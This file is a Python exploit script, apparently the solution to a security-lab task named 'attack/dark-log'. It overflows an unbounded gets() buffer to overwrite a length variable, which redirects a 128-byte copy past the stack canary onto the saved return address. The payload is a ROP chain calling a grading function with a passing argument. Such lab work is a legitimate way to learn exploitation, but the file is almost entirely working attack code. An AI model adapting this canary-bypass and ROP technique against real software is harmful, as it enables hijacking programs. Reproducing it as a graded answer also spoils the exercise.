#!/usr/bin/env python3
"""Task 4: canary-bypass payload for attack/dark-log.

input() layout (see disassembly):
    expression[128]  at rbp-0x120
    logMsg[128]      at rbp-0xa0
    len (int)        at rbp-0x20
    canary           at rbp-0x08
    saved rbp        at rbp+0x00
    saved rip        at rbp+0x08

gets(expression) is unbounded, then input() copies 128 bytes from
expression to logMsg + len.  `len` is read *after* gets, so we can overwrite
it.  Setting len = 0xa0 makes the destination rbp+0, so the 128-byte copy
rewrites saved rbp / saved rip while leaving the canary at rbp-0x8 intact.

The copied source is expression[0:128]:
    [0:8]   junk rbp
    [8:16]  ret gadget (0x4018a4)  -> alignment
    [16:24] pop rdi; ret (0x4018a3)
    [24:32] 4
    [32:40] grade_eval (0x401677)
    [40:48] 0 (crash after grade_eval already flushed stdout; fine)
"""
import struct
import sys

RET = 0x4018A4
POP_RDI = 0x4018A3
GRADE_EVAL = 0x401677

chain = b""
chain += b"\x41" * 8                       # junk saved rbp
chain += struct.pack("<Q", RET)            # align stack
chain += struct.pack("<Q", POP_RDI)        # pop rdi; ret
chain += struct.pack("<Q", 4)              # rdi = 4 -> "Hope A ..."
chain += struct.pack("<Q", GRADE_EVAL)     # grade_eval(4)
chain += struct.pack("<Q", 0)              # returns here after grade_eval
chain = chain.ljust(128, b"\x90")

payload = chain
payload += b"B" * 128                      # overwrite logMsg; not copied back
payload += struct.pack("<i", 0xA0)         # overwrite len at rbp-0x20
payload += b"\n"

sys.stdout.buffer.write(payload)
